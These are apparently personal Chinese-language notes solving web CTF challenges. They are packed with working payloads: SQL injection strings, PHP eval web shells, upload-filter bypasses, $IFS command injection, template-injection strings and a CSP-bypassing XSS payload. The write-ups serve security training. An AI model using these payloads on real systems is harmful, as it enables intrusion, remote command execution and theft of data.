?num=1e4&md5=0e215962017&get_flag=tac{IFS}fllllllllllllllllllllllllllllllllllllllllaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaag

这里的$IFS后面加字母必须添加花括号{}

```

![[Pasted image 20261015143435.png]]

```
还有一个玩法是： tac$IFS`ls` 这里的 ` 需要编码成 %60 ==>> tac$IFS%60ls%60
```

![[Pasted image 20261015144207.png]]



题目

```
[[HGAME 2023 week1]Classic Childhood Game - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3485)
```

![[Pasted image 20261015144734.png]]

```
逐个查看，如果得到思路，会贴出来
```

![[Pasted image 20261015144617.png]]

```
Events.js
```

![[Pasted image 20261015144605.png]]

```
粘贴到控制台（其实这步也可不用操作），并调用该函数，得到flag
```

![[Pasted image 20261015144626.png]]


题目

```
https://www.nssctf.cn/problem/2023/
[NISACTF 2022]midlevel
```

![[Pasted image 20261015150100.png]]

看到右上角的ip，我想到了
```
X-Forwarded-For方法
```
验证得到

![[Pasted image 20261015150145.png]]

![[Pasted image 20261015150205.png]]

![[Pasted image 20261015150213.png]]

![[Pasted image 20261015150229.png]]

![[Pasted image 20261015150245.png]]

![[Pasted image 20261015150255.png]]

得到flag


题目

```
[[鹤城杯 2021]Middle magic - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/464)
```

![[Pasted image 20261015161126.png]]

```
preg_replace() 当遇到换行\n时结束，所以我们使用 \n 编码为 %0a

?aaa=%0apass_the_level_1%23
```

![[Pasted image 20261015162149.png]]

```
?admin[]=1&root_pwd[]=2&level_3={"result":0}
但是双引号会被截断，所以我们需要url编码
```

![[Pasted image 20261015163936.png]]




题目

```
https://www.nssctf.cn/problem/3351/
[MoeCTF 2022]what are y0u uploading？
```

![[dbda71ac-baf3-4310-9606-b36654e762d3.png]]

发现必须是这三个后缀，我们改个后缀提交，发现

![[Pasted image 20261015165135.png]]

注意这里是f1ag.php，所以我们改一下名字即可

![[Pasted image 20261015165240.png]]



题目

```
https://www.nssctf.cn/problem/2666
[SWPUCTF 2022 新生赛]numgame
```

![[QQ_1792056397318.png]]

![[Pasted image 20261015173211.png]]
![[Pasted image 20261015173226.png]]


![[Pasted image 20261015172717.png]]

```
这里的call_user_func()可以调用函数名、类方法，格式为 类名::方法名
所以这里可以写
?p=nss::ctf
用bp看，因为回显看不了
注意这里要求不能有n或者c，所以我们需要首字符大写
?p=Nss::Ctf
```

![[Pasted image 20261015172949.png]]

```
要使用nss2
?p=Nss2::Ctf
```

![[Pasted image 20261015173126.png]]




题目

```
[[NISACTF 2022]level-up - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2036)
```

```
MD5比较类型， 
QNKCDZO
240610708
```

```
这个强比较类型没法做
```


题目

```
[[SWPUCTF 2022 新生赛]webdog1__start - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2641)
```

![[Pasted image 20261015211152.png]]

```
?web=0e215962017
```

![[Pasted image 20261015211249.png]]

```
什么都没有，在网络中找到了地址
```

![[Pasted image 20261015211325.png]]

![[Pasted image 20261015211352.png]]

```
得到
```

![[Pasted image 20261015211540.png]]

```
?get=system('ls$IFS/');
?get=eval($_GET[2]);&2=system(%27cat%20/f*%27);
```

![[Pasted image 20261015211714.png]]

![[Pasted image 20261015211918.png]]



题目

```
[[SWPUCTF 2022 新生赛]funny_php - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3083)
```

![[Pasted image 20261015212013.png]]


```
curl -X POST "http://node4.anna.nssctf.cn:22218/?num=1e9&str=NNSSCTFSSCTF" -d "md5_1=QNKCDZO&md5_2=240610708"

解释：
	num=1e9 科学计数
	str=NNSSCTFSSCTF 他只做一次检查
	md5_1=QNKCDZO&md5_2=240610708
		QNKCDZO
		240610708
```



题目

```
[[CISCN 2019华北Day2]Web1 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1)
```

```
这道题有点难
```

![[Pasted image 20261016070215.png]]

```
没思路看题解

通过判断得知是 布尔注入, 并且需要写脚本爆破,
得到flag

```

![[Pasted image 20261115193104.png]]



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dmy&challenge=8865c283-9128-46d3-bffe-000a60e89edf)
[强网杯 2019]随便注
```

![[Pasted image 20261023194201.png]]

```
发现在 1'; 可以随便写sql命令，我们直接查
查询库
1'; show databases;#
```

![[Pasted image 20261023201410.png]]

```
查询表
1'; show tables;#
```

![[Pasted image 20261023201459.png]]

```
查询第一个表里面的所有字典
1'; show columns from `1919810931114514`;#
```

![[Pasted image 20261023201611.png]]

```
这里我们参考题解
[buuctf[强网杯 2019]随便注 1(超详细，三种解法）-CSDN博客](https://blog.csdn.net/m0_73734159/article/details/134049744)

handler 一行一行读取内容
open 打开
as 更改名
read next 读取数据文件

1'; handler `1919810931114514` open as a; handler a read next;#
```

![[Pasted image 20261023201904.png]]



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&category=WEB&solved=false&challenge=80d54ccd-54fd-4266-b294-40cccd43c06e)
[极客大挑战 2019]Knife
```

![[Pasted image 20261023202327.png]]

```
curl -X POST "http://1e588d29dd9180487f724173.http-ctf2.dasctf.com/" -d "Syc=system('cat /flag');"
```



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&category=WEB&solved=false&challenge=5ad91e08-7f79-4217-a9ef-8b052c1ca3f0)
[极客大挑战 2019]Secret File
```

![[Pasted image 20261023203340.png]]

```
有点意思的一道题，看源码得到路径
```

![[Pasted image 20261023203358.png]]

![[Pasted image 20261023203416.png]]

```
点击后进入另一个页面，这里用bp或者curl都可以，我是用的是curl
右击复制 SECRET 链接 
curl "地址"
```

![[Pasted image 20261023203448.png]]

```
curl "http://3f2a242f19349690350538cc.http-ctf2.dasctf.com/action.php"
```

![[Pasted image 20261023203555.png]]

![[Pasted image 20261023203618.png]]

```
注意到他想让我用
file=php://filter/convert.base64-encode/resource=flag.php
得到源码，解码得到flag
```

![[Pasted image 20261023204421.png]]



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dmy&challenge=f5c95f27-83a5-4bb1-80b5-2e3862e67f30)
[极客大挑战 2019]PHP
```


```
下载备份文件, 用 direaseard 扫一下 得到目录 /www.zip. 下载得到 php
```

![[Pasted image 20261028101802.png]]

```
其中, 我们构造链路:
进入 __construct -> __destruct
注意这里的 __wakeup 会重置变量, 我们需要将属性改为 比原属性大 的 值.
以及 __construct 中的参数数量需要2个, 我们可以直接传入 admin、 100.
```

![[Pasted image 20261028102055.png]]

```
O:4:"Name":2:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
将属性改为 3或者别的比2大的值.

O:4:"Name":3:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
```

![[Pasted image 20261028102134.png]]

```
得到flag
```




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=0b71e8af-c42e-4ed5-a3c2-628744b2e19d)
[极客大挑战 2019]Upload
```

```
发现是文件上传, 那我直接构造一个php脚本.
<?php @eval($_GET['cmd']); ?>
但是让用图片, 那就将文件改为 png, 
但是还有 <? 检查, 那么我们需要使用 html
```

![[Pasted image 20261104111256.png]]


![[Pasted image 20261104104434.png]]

```
<script language="php">@eval($_POST['pwd']);</script>
```




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=2d1119f1-602e-49ed-b145-b68429a92633)
[BSidesCF 2020]Had a bad day
```

```
进入页面发现就是让你选选项, 然后给你出图片, 其中的
[Had a bad day?](http://357d98c990623219fb021b74.http-ctf2.dasctf.com/index.php?category=woofers)
有这个参数, 我还以为可以直接输 1' 或者 1"
但是试了半天不行,

看题解才知道, 需要用=woofers' 才行
```

![[Pasted image 20261106092332.png]]

```
他说这个是php文件不需要加后缀, 否则就会变成 index.php.php, 没有办法读取.
那我们是不是可以用php伪协议直接看 index 的源码,

php://filter/convert.base64-encode/resource=index
发现不行, 翻了一下笔记, 有的时候需要加 read=
php://filter/read=convert.base64-encode/resource=index
才行,

这里需要加 read=
```

![[Pasted image 20261106093345.png]]

![[Pasted image 20261106093517.png]]

```
就是将参数值传给 file, 然后检查file是否为空, 读取参数值的.php
那么我们能不能用 目录穿越呢? 没有过滤其他字符.

知道了他的逻辑, 那么我们构造 payload.

=woofers/../flag
```

![[Pasted image 20261106094053.png]]

```
读不出来我们就用伪协议再读一次.
?category=php://filter/read=convert.base64-encode/resource=flag
?category=php://filter/read=convert.base64-encode/resource=/flag
?category=php://filter/read=convert.base64-encode/resource=/../flag
?category=php://filter/read=convert.base64-encode/resource=meowers/../flag

他这个index.php的代码好像就是要你一定要包含 meowers 或者 另一个.

CTF2{c68c3acb-2949-4f36-b531-8c4a288148b3}
```



题目

```
[学生学习页面](https://mooc1.chaoxing.com/mycourse/studentstudy?chapterId=1274663510&courseId=268646869&clazzid=158457294&cpi=476818682&enc=d9473a7c1bea6f0d4adb7045e1af90f8&mooc2=1&hidetype=0&fanyaVersion=0&openc=81b2c6449e60adb514c6f45b680f32d6)
[极客大挑战 2019]Http
```

```
得到了Secret.php, 查看发现

# It doesn't come from 'https://Sycsecret.buuoj.cn'
奥, 它是想让我们从 https://Sycsecret.buuoj.cn 访问它.

bp 抓包
```

![[Pasted image 20261106095712.png]]

```
Peferer: 源地址
User-Agent: 浏览器
X-Forwarded-For: 127.0.0.1

但是不知道为什么参数正确, 但是得不到flag.

得到flag
```





题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=4fe6a86b-7ae0-4d8f-91d1-58740f39364a)
[WesternCTF2018]shrine
```

![[Pasted image 20261106104419.png]]

![[Pasted image 20261106104713.png]]

![[Pasted image 20261106111919.png]]

```
那我们既然不能使用 config, 和 self.
我们尝试使用 url_for.__globals__['current_app'].config
可以先看一下有哪些怕配置, 当然一般情况下我们都有 current_app
得到flag

当然我们也可以使用 get_flashed_messages.__globals__['current_app'].config

得到flag
```

![[Pasted image 20261106112631.png]]



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=807e72bc-9f4b-4761-8ddb-670dfe0fe536)
[BSidesCF 2019]Kookie
```

![[Pasted image 20261106114542.png]]

![[Pasted image 20261106114549.png]]

```
他就给了你一个账号, 你登上去, 但是没有给你flag
他说 login in as admin!
那我们只有抓包改 Cookie 值 这个思路, 
Cookie: username=admin
得到flag
```

![[Pasted image 20261106114351.png]]

![[Pasted image 20261106114620.png]]





题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=bb0eb268-3f56-4512-bd54-2c3a6dbb0f5c)
[NewStarCTF 2023 公开赛道]泄漏的秘密
```

![[Pasted image 20261106120020.png]]

```
没有任何线索, 我们只能使用dirseach 扫描, 或者蒙备份文件名一般都是 www.zip
得到文件, 后面是两端flag, 拼接到 flag

PART ONE: flag{r0bots_1s_s0_us3ful_4nd_www.zip_1s_s0_d4ng3rous}
```

![[Pasted image 20261106115943.png]]

![[Pasted image 20261106115956.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=30c90c3e-2227-4263-8218-9494728f4c38)
[极客大挑战 2019]BabySQL
```

```
先登录, 随便输一个, 
?username=1&password=2
密码错错误
assword=2' or 1=1 %23
登录得到密码, 但是这个密码没用
```

![[Pasted image 20261106122834.png]]

```
爆破列数发现这里把 or 过滤了.
2' order by 4 %23
password=2%27%20order%20by%204%20%23

那么写成:
2' o\rder by 4 %23
2' oorrder by 4 %23
都可以
爆破得到了
三列
```

![[Pasted image 20261106122921.png]]

![[Pasted image 20261106123038.png]]

```
那么我们使用
union select 1,2,3 %23
发现 union select 也被过滤了.
那么我们使用
双写
ununionion selselectect 1,2,3 %23
得到注入点
```

![[Pasted image 20261106123302.png]]

```
2' union select 1,database(),3 %23
2' union select 1,database(),group_concat(table_name) from information_schema.tables where table_scheam='geek' %23

经过不断的尝试
发现 from 和 where 都被禁用了

2' ununionion selselectect 1,database(),group_concat(table_name) frfromom information_schema.tables whewherere table_schema='geek' %23

2%27%20uniunionon%20seselectlect%201,database(),group_concat(table_name)%20frfromom%20infoorrmation_schema.tables%20whewherere%20table_schema=%27geek%27%20%23
```

![[Pasted image 20261106123844.png]]

![[Pasted image 20261106123834.png]]

```
2' union select 1,database(),group_concat(column_name) from information_schema.columns where table_name='b4bsql' %23

2' ununionion selselectect 1,database(),group_concat(column_name) frfromom infoorrmation_schema.columns whewherere table_name='b4bsql' %23

2%27%20uniunionon%20seselectlect%201,database(),group_concat(column_name)%20frfromom%20infoorrmation_schema.columns%20whewherere%20table_name=%27b4bsql%27%20%23
```

![[Pasted image 20261106124341.png]]

```
2' union select 1,database(),group_concat(id,username,password) from b4bsql.id %23

2' ununionion selselectect 1,database(),group_concat(id,username,password) frfromom b4bsql %23

2' ununionion selselectect 1,database(),group_concat(id,username,passwoorrd) frfromom b4bsql %23

得到 flag
```

![[Pasted image 20261106124600.png]]




```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=883ca44e-433e-4c7e-9990-921a837fbb8a)  
[护网杯 2018]easy_tornado
```

![[Pasted image 20261108112710.png]]

![[Pasted image 20261108112720.png]]

![[Pasted image 20261108112730.png]]

![[Pasted image 20261108112738.png]]

![[Pasted image 20261108113023.png]]

```
尝试/file?filename=/fllllllllllllag&filehash=e03430f6a4745f69bcf51bd99a8f1546
但是报错, 查看题解得知, 这个是 Tornado模板注入, 那么我们直接尝试 {{6 * 6}} 验证, 得到了不同的回显, 说明确实是了.

那么直接用 {{handler.settings}} 得到环境变量, 即 cookie_sercet
299bc39c-3f46-47d8-aa79-bff357984e4e

先对 /fllllllllllllag md5 加密
然后拼接 299bc39c-3f46-47d8-aa79-bff357984e4e + /fllllllllllllag md5 加密  再进行 md5加密, 得到
/fllllllllllllag 的 filehash

访问 file?filename=/fllllllllllllag&filehash=c6dd57917acd5ca16fb1728807d204d2
得到flag
```

![[Pasted image 20261108111831.png]]

![[Pasted image 20261108112617.png]]

```
3bf9f6cf685a6dd8defadabfb41a03a1
b'299bc39c-3f46-47d8-aa79-bff357984e4e3bf9f6cf685a6dd8defadabfb41a03a1'
c6dd57917acd5ca16fb1728807d204d2
```

![[Pasted image 20261108113447.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=e5db6ed5-5f78-4f61-80ad-8d89b39354be)
2048

签到题, 在源码中发现很多注释, 直接搜游戏 等关键字检索, 得到 flag
```



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=2de2dc7b-095d-4430-a91f-dee7823b7666)
[极客大挑战 2019]BuyFlag
```

![[Pasted image 20261108115621.png]]

![[Pasted image 20261108115756.png]]

![[Pasted image 20261108115846.png]]

![[Pasted image 20261108120447.png]]

```
抓包发现 他的 Cookie 中有 user = 0, 那我们给改成 user=1

curl -X POST "http://34e835091604ab322eba803e.http-ctf2.dasctf.com/pay.php" -H "Cookie: user=1"

我们现在是学生了, 

is_numeric, 判断这个值是 "数字" 或者 "数字字符串", 如果是 就返回 True, 不是就返回 False,
且下面还是和 == 404 弱比较, 那么我们使用 404a, 得到密码.

最后显示金额不够, 我们尝试 money=10000000, 不行, 我们尝试 moeny=1e10000, 不行, 我们尝试 money[]=1000

得到 flag
curl -X POST "http://34e835091604ab322eba803e.http-ctf2.dasctf.com/pay.php" -H "Cookie: user=1" -d "password=404a" -d "money[]=100"
```







题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=c4852766-9ea7-42ac-85ec-087e2ab9cf82)
[极客大挑战 2019]HardSQL
```

```
这个题需要报错注入, extractvalue()
还需要异或连接函数, 
=2'^extractvalue(1,concat(0x5c,(select(database())))) %23

然后我们就可以在里面构造Payload, 

=2'^extractvalue(1,concat(0x5c,(select(group_concat(table_name))from(information_schema.tables)where(table_schema)like('geek'))))%23
这里把 = 给过滤了, 我们使用 like


=2'^extractvalue(1,concat(0x5c,(select(group_concat(column_name))from(information_schema.columns)where(table_name)like('H4rDsq1'))))%23

XPATH syntax error: '\id,username,password'


=2'^extractvalue(1,concat(0x5c,(select(group_concat(password))from(H4rDsq1))))%23

XPATH syntax error: '\CTF2{40e1d0f6-4856-48f5-9863-80'

试了半天substr, 不行
=2'^extractvalue(1,concat(0x5c,substr((select(group_concat(password))from(H4rDsq1)),33,32)))))%23

改用updatexml
可以看长度
=2'^updatexml(1,concat(0x5c,length((select(password)from(H4rDsq1))),0x7e),1)%23
XPATH syntax error: '\42~'

然后再得到flag的右半边
=2'^updatexml(1,concat(0x5c,right((select(group_concat(password))from(H4rDsq1)),25),0x7e),1)%23

XPATH syntax error: '\0f6-4856-48f5-9863-80607ae7be52'


='^updatexml(1,concat(0x5c,right((select(group_concat(password))from(H4rDsq1)),25),0x7e),1)%23
XPATH syntax error: '\6-48f5-9863-80607ae7be52}~'

那就是
CTF2{40e1d0f6-4856-48f5-9863-80607ae7be52}
```





题目

```
[CTFHub](https://www.ctfhub.com/#/skilltree)
整数型注入

验证是 数字型还是字符型
1 and 1=2 会回显
1 and 1=1 不会回显

然后就是常规测试 1 order by 数字

只有两列

-1 union select 1,2
-1 union select database(),2
-1 union select database(),group_concat(table_name) from information_schema.tables where table_schema=database()
-1 union select database(),group_concat(column_name) from information_schema.columns where table_column='flag'
-1 union select database(),group_concat(flag) from flag

得到flag
```

![[Pasted image 20261110164144.png]]




```
[CTFHub](https://www.ctfhub.com/#/skilltree)
字符型注入

常规字符注入, 前面有讲过, 这里就不赘述了

得到flag
```

![[Pasted image 20261110164559.png]]





题目

```
[CTFHub](https://www.ctfhub.com/#/skilltree)
报错注入

1 and (select extractvalue(1,concat(0x7e,(select database()))))

1 and (select extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='sqli'))))

1 and (select extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.columns where column_name='flag')))

1 and (select extractvalue(1,concat(0x7e,(select group_concat(FLAG,FLAG,flag) from flag))))
得到flag, 
ctfhub{1ea4610d25ac59a86849d2b4'

发现可以用 updatexml 函数
1 union select updatexml(1,concat(0x7e, right((select(group_concat(flag)) from sqli.flag) ,31),0x7e),1)
tfhub{1ea4610d25ac59a86849d2b4}'

```




题目

```
[[MoeCTF 2021]2048 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3410)

看到游戏, 一般都是需要我们去修改分数或者其他的, 当然也可以先检查一下.

没检查到flag, 我们直接用看源码, 查找over 发现在结束之前会检查 gameover 函数, 但是这个函数好像没有什么用, 我们继续检查, score

发现在 getFlag 中有检查信息, 我们直接将 访问 /flag.php?score=20000000 得到flag

NSSCTF{0eb7f980-678a-4054-b082-b5828eecad4f}
```

![[Pasted image 20261115194844.png]]

![[Pasted image 20261115194912.png]]




题目

```
[[HDCTF 2023]SearchMaster - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3785)

打开发现是要我们post传入 data 参数, 我们先分辨他是什么, 尝试传入 ssti

发现 ${7*7}, a{*123456*}b, {{7*7}} 都可以,
{{7*'7}'} 报错了, 那我们再尝试 smarty

{$smarty.version}
得到版本号, 确定是 smarty ssti

{if system('ls /')}{/if}
执行 得到 目录, 直接访问

{if system('cat /flag_13_searchmaster')}{/if}
得到flag

NSSCTF{2d32b651-8a28-45cc-9988-4295845a2ac8}
```

![[Pasted image 20261115200633.png]]

![[Pasted image 20261115200651.png]]

![[Pasted image 20261115200713.png]]

![[Pasted image 20261115200726.png]]

![[Pasted image 20261115200740.png]]

![[Pasted image 20261115200752.png]]

![[Pasted image 20261115200807.png]]




题目

```
[[MoeCTF 2021]Web安全入门指北—GET - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3412)

/?moe=flag

签到题
```




题目

```
[[NSSRound#8 Basic]MyDoor - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3483)

?file=php://filter/convert.base64-encode/resource=index.php
?file=php://filter/read=convert.base64-encode/resource=index.php

得到了源码, 这里尝试使用N_S.S 发现没有用, 查看题解得知需要在 php 处理时 会将 [ 当作 _ 来执行,
所以我们直接编写payload为, N[S.S=system('ls%20/');
得到目录
但是找了半天没找到, 题解说明在 phpinfo 中, 我们进入 phpinfo
N[S.S=phpinfo();
得到flag
```

![[Pasted image 20261115201438.png]]

![[Pasted image 20261115201659.png]]

![[Pasted image 20261115201943.png]]



题目

```
[[GKCTF 2021]easycms - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1379)


查看题解得知这道题有很多种方法, 我们先通过目录扫描进入到其中, 
我们先进入 
设计 -> 导出主题 -> 随便输 -> 然后我们会得到文件, 
拷贝下载地址, 得到了路径, 解码得到完整路径, 然后将 /flag 替换到最后, 得到flag.

http://node4.anna.nssnode.cn:21760/admin.php?m=ui&f=downloadtheme&theme=L3Zhci93d3cvaHRtbC9zeXN0ZW0vdG1wL3RoZW1lL2RlZmF1bHQvMS56aXA=
from base64
/var/www/html/system/tmp/theme/default/1.zip 

但是我尝试了一下这个方法, 发现不行.
```


![[Pasted image 20261115204753.png]]

![[Pasted image 20261115205004.png]]

![[Pasted image 20261115205034.png]]

![[Pasted image 20261115205134.png]]


```
然后我们尝试 在自定义首页编辑php源代码, 

结果说我们要先创建一个文本 在他指定的目录,

我们打开设计的素材库上传一个txt, 用目录穿越.
把他的路径复制过来, 然后把后缀去掉, 发现不行

system("ls /");
发现改了全局的, 再 cat /flag 得不到回显, 我们多改几个地方多找找就可以.
```

![[Pasted image 20261115212853.png]]

![[Pasted image 20261115212757.png]]

![[Pasted image 20261115212803.png]]



题目

```
[ctf.show](https://ctf.show/challenges#Cookie%E4%BC%AA%E9%80%A0-4566)

## Cookie伪造

还是之前的平台, 题目给出提示, 估计是改 cookie
发现里面没有 User: ...

没思路看题解得知, 
用户名 和 密码是一样的, 进入后 只是访客账号.

找到了 Cookie 后面的 role=guest
我们需要改成admin, 这样访问得到flag

CTF{cookie_injection_is_fun}
```

![[Pasted image 20261116104540.png]]

![[Pasted image 20261116104526.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=f7742433-8c0b-4f26-84b9-375b880904b6)
  
[ACTF2020 新生赛]Upload

上传以后发现, 是在 web 页面直接输出照片, 没有检测, 那么我们,

改成 phtml, 发现没有 回显, 

那么我们改成 phpinfo, 发现还是没有 flag,
那我们改成post呢, 还是不行, 

虽然现在才说, 但是很早发现了一个问题, 蚂剑或者菜刀能连接, 但是 crul 却不能连接.
```

![[Pasted image 20261116142600.png]]

![[Pasted image 20261116150736.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=e9baf08f-5f6e-40b8-953f-2c30689f6c05)
[CISCN2019 华北赛区 Day2 Web1]Hack World



```






```
越姐定制

[CTFHub](https://www.ctfhub.com/#/skilltree)
# CTFHub 文件上传 - js前端验证

首先我们先写一个木马 <?php @eval($_GET['cmd']); ?>
然后发现必须要gif等格式, 我们修改后再次访问发现不能正常访问.


抓包修改为 php 后缀, 因为 Type 是图片格式, 所以我们可以正常上传, 上传后我们
访问 /var/www/html/f*
得到flag

```

![[Pasted image 20261116191828.png]]


![[Pasted image 20261116191520.png]]

![[Pasted image 20261116191901.png]]






题目

```
越姐定制

[CTFHub](https://www.ctfhub.com/#/skilltree)

MIME绕过

mime一般都是文件类型检测之类的, 那我们用 bp 改一下类型就行了

我们在上传文件, 修改类型, 
但是上传后, 我发现

无论我怎么访问, 都不能得到flag

那我们用最笨的办法, 将命令写死到 php 中.

<?php @eval(system('ls /'));?>
<?php system('ls /'); ?>

<?php @eval(system('cat /var/www/html/flag_1262924051.php'));?>
<?php system('cat /var/www/html/flag_1262924051.php'); ?>

但是直接访问不行, 我们拔取源码, 得到flag

ctfhub{86e2dde52323bd9424405df6}
```


![[Pasted image 20261116201125.png]]

![[Pasted image 20261116201237.png]]

![[Pasted image 20261116201907.png]]





题目

```
越姐定制

[CTFHub](https://www.ctfhub.com/#/skilltree)

文件头检查

尝试上传该类型发现, 不行. 根据题解得知, 我们需要往php 中添加文件头编码, 
例如 gif : GIF87a
那么脚本为:

GIF87a
<?php @eval($_GET['cmd']); ?>

但是只能硬编码, 访问了一下还是访问不到
<?php @eval(system('ls /')); ?>
<?php system('ls /'); ?>

<?php @eval(system('ls /var/www/html')); ?>
<?php system('ls /var/www/html'); ?>

<?php @eval(system('cat /var/www/html/flag_3256621596.php')); ?>
<?php system('cat /var/www/html/flag_3256621596.php'); ?>

最后不给回显, 我们使用 curl 得到flag
curl "http://challenge-dd2eb61dc62b049e.sandbox.ctfhub.com:10800/upload/test3.php"

得到flag
ctfhub{ec166d5b27ccfee6ca8d7b73}

```

![[Pasted image 20261116205903.png]]

![[Pasted image 20261116210330.png]]



```
越姐定制

[CTFHub](https://www.ctfhub.com/#/skilltree)

00截断

我们先要知道 PHP 5.2版本中的 00截断原理, 例如我们的变量为
$filename = "shell.php%00.jpg"

include $filename;
// 之际上包含的是 shell.php

那我们几乎等于上传一个 jpg 的图片文件, 而引用的却是一个 php 文件.

那我们我们构造 更改头目录 和 上传的名字
test4.php%00.gif

但是还是不能直接用 <?php @eval($_GET['cmd']); ?>
我们只能使用 硬编码, 然后访问 /upload/test4.php, 就可以得到回显

GIF87a
<?php @eval(system('ls /')); ?>
GIF87a
<?php system('ls /'); ?>

GIF87a
<?php @eval(system('ls /var/www/html')); ?>
GIF87a
<?php system('ls /var/www/html'); ?>

GIF87a
<?php @eval(system('cat /var/www/html/flag_4486685.php')); ?>
GIF87a
<?php system('cat /var/www/html/flag_4486685.php'); ?>

最后curl 得到flag
curl "http://challenge-b4c84b9b6f97bdec.sandbox.ctfhub.com:10800/upload/test4.php"
ctfhub{5b49657d17192c25384e6319}
```

![[Pasted image 20261116213328.png]]

![[Pasted image 20261116213307.png]]

![[Pasted image 20261116214047.png]]


```
[CTFHub](https://www.ctfhub.com/#/skilltree)
布尔盲注

sqlmap -u "..." --dbs, 得到
available databases [4]:
[*] information_schema
[*] mysql
[*] performance_schema
[*] sqli


sqlmap -u "..." -D sqli --tables 得到
Database: sqli
[2 tables]
+------+
| flag |
| news |
+------+

sqlmap -u "..." -D sqli -T flag --columns --dump 
ctfhub{a4782cdaa2b169be492fca0b}
Database: sqli
Table: flag
[1 entry]
+----------------------------------+
| flag                             |
+----------------------------------+
| ctfhub{a4782cdaa2b169be492fca0b} |
+----------------------------------+

```




```
[[SWPUCTF 2022 新生赛]xff - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2884)

-H "X-Forwarded-For: 127.0.0.1" 
-H "Referer: index.php"
```




```
[[AFCTF 2021]BABY_CSP - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1409)

CSP 内容安全策略, 这个可以只允许加载自己域名 self 或者 可信域名的 JS 脚本.
禁用危险行为, 默认情况下, CSP 会禁用内联脚本, 直接写在 <script>...</script> 和 eval() 等函数中.

发现在 script 中的 nonce 是不变的, 所以我们使用 这个作为 我们的scrip

school=<script nonce="29de6fde0db5686d">alert(flag)</script>

http://node4.anna.nssnode.cn:24719/?school=<script>nonce="29de6fde0db5686d">alert(flag)</script>

NSSCTF{a940e425-b483-41f9-960b-78b3e5ce38c9}
```

![[Pasted image 20261119144101.png]]

![[Pasted image 20261119144500.png]]

![[Pasted image 20261119144858.png]]


















